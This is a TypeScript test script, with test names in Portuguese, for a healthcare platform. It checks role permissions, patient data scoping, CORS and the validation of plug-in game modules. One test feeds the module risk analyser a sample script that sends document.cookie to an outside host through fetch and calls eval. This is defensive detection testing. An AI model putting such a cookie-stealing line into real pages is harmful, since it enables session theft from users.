import { can, patientWhere, PERM } from '../api/src/lib/perm.ts';
import { corsHeaders, parseOrigins } from '../api/src/lib/cors.ts';
import { validarModulo, sanitizarMetricas, limitarParametros } from '../api/src/lib/modulo.ts';
import { readFileSync, readdirSync } from 'fs';
let falhas = 0; const chk = (n: string, ok: boolean, x = '') => { if (!ok) falhas++; console.log((ok ? 'ok    ' : 'FALHA ') + n + (x ? ' — ' + x : '')); };
chk('médico define tudo', (['paciente:criar', 'clinico:escrever', 'treino:escrever', 'dieta:escrever'] as const).every((a) => can('MEDICO', a)));
chk('fisioterapeuta define treino, não dieta', can('FISIOTERAPEUTA_ESPECIALISTA', 'treino:escrever') && !can('FISIOTERAPEUTA_ESPECIALISTA', 'dieta:escrever'));
chk('nutricionista define dieta, não treino', can('NUTRICIONISTA', 'dieta:escrever') && !can('NUTRICIONISTA', 'treino:escrever'));
chk('só médico e gestor instalam módulos', can('MEDICO', 'modulo:instalar') && can('GESTOR_CLINICA', 'modulo:instalar') && !can('FISIOTERAPEUTA_GENERALISTA', 'modulo:instalar') && !can('PACIENTE', 'modulo:instalar'));
chk('escopo: paciente e cuidador só o vinculado', JSON.stringify(patientWhere('PACIENTE', 'U')) === '{"usuarioId":"U"}' && JSON.stringify(patientWhere('CUIDADOR', 'U')) === '{"cuidadorId":"U"}');
chk('escopo: profissional pelos pacientes que acompanha ou equipe', 'OR' in patientWhere('NUTRICIONISTA', 'U'));
chk('perfis conhecidos', Object.keys(PERM).length === 7);
const ok = parseOrigins(undefined); chk('CORS libera o app e nega origem desconhecida', corsHeaders('https://localhost', ok)['Access-Control-Allow-Origin'] === 'https://localhost' && Object.keys(corsHeaders('https://evil.com', ok)).length === 0);
const R = new URL('../modules', import.meta.url).pathname;
for (const d of readdirSync(R)) { const m = JSON.parse(readFileSync(`${R}/${d}/manifest.json`, 'utf8')), h = readFileSync(`${R}/${d}/index.html`, 'utf8'); chk('módulo ' + d + ' válido', validarModulo(m, h).length === 0); }
const m = JSON.parse(readFileSync(`${R}/memoria-visual/manifest.json`, 'utf8')), h = readFileSync(`${R}/memoria-visual/index.html`, 'utf8');
chk('rejeita id, especialidade e jogo sem SDK', validarModulo({ ...m, id: 'AB' }, h).includes('id') && validarModulo({ ...m, especialidades: ['x'] }, h).includes('especialidades') && validarModulo(m, '<html>' + 'x'.repeat(80) + '</html>').length > 0);
chk('métricas e parâmetros sanitizados', JSON.stringify(sanitizarMetricas(m, { acerto: '90', erros: 'abc', hack: 9 })) === '{"acerto":90}' && JSON.stringify(limitarParametros(m, { pares: 99, exposicaoMs: 100 })) === '{"pares":10,"exposicaoMs":500}');
{
  const { analisarRiscos } = await import('../api/src/lib/modulo.ts');
  const R2 = new URL('../modules', import.meta.url).pathname;
  for (const d of readdirSync(R2)) chk('módulo ' + d + ' sem achados de risco alto', !analisarRiscos(readFileSync(`${R2}/${d}/index.html`, 'utf8')).some((a: { nivel: string }) => a.nivel === 'alto'));
  const ruim = analisarRiscos("<script>fetch('https://x.com/?c='+document.cookie);eval(a);top.location='x';parent.postMessage({type:'result'},'*')</script>").map((a: { regra: string }) => a.regra);
  chk('detecta rede, cookie, eval e acesso ao topo; ignora parent.postMessage', ruim.some((x: string) => x.includes('rede')) && ruim.includes('document.cookie') && ruim.includes('eval()') && ruim.some((x: string) => x.includes('pai/topo')), ruim.length + ' achados');
  chk('parent.postMessage sozinho não é risco', analisarRiscos("parent.postMessage({type:'ready'},'*')").length === 0);
}
process.exit(falhas ? 1 : 0);
